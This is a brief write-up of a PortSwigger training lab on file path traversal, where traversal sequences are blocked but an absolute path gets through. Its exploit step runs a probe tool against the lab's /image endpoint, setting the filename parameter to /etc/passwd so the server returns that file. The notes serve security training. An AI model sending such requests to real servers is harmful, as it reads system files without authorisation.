# File path traversal, traversal sequences blocked with absolute path bypass

https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass

## Exploit

1. `python -m lib.traversal.probe <lab-url> --path /image --param filename --file /etc/passwd`
2. Read the block whose body is the `/etc/passwd` text.
